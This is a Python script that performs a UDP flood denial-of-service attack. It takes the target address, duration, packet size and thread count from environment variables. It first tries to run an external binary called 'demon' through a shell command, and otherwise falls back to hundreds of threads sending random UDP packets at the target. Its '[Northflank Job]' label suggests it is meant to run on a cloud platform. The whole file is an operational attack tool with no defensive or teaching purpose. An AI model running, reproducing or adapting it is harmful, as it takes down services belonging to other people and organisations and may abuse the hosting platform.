import subprocess
import sys
import os
import time
import threading
import socket

def get_env(key, default):
    return os.getenv(key, default)

def main():
    ip = get_env('TARGET_IP', '127.0.0.1')
    port = int(get_env('TARGET_PORT', 80))
    duration = int(get_env('ATTACK_DURATION', 1200))
    size = int(get_env('PACKET_SIZE', 1200))
    threads = int(get_env('THREADS', 300))

    print(f"[Northflank Job] Target: {ip}:{port}, Duration: {duration}s")

    if os.path.exists("demon"):
        os.chmod("demon", 0o755)
        try:
            cmd = f"./demon {ip} {port} {duration} {size} {threads}"
            subprocess.run(cmd, shell=True, timeout=duration + 60)
            return
        except Exception as e:
            print(f"Binary failed: {e}, fallback to Python")

    start = time.time()
    total_sent = 0
    stop_flag = threading.Event()

    def attack_thread():
        nonlocal total_sent
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        payload = os.urandom(size)
        sent = 0
        while not stop_flag.is_set():
            if time.time() - start >= duration:
                break
            try:
                s.sendto(payload, (ip, port))
                sent += size
            except:
                pass
        s.close()
        total_sent += sent

    ts = []
    for _ in range(min(threads, 500)):
        t = threading.Thread(target=attack_thread, daemon=True)
        t.start()
        ts.append(t)

    time.sleep(duration)
    stop_flag.set()
    for t in ts:
        t.join(timeout=2)
    print(f"Sent: {total_sent / (1024*1024):.2f} MB")

if __name__ == "__main__":
    main()
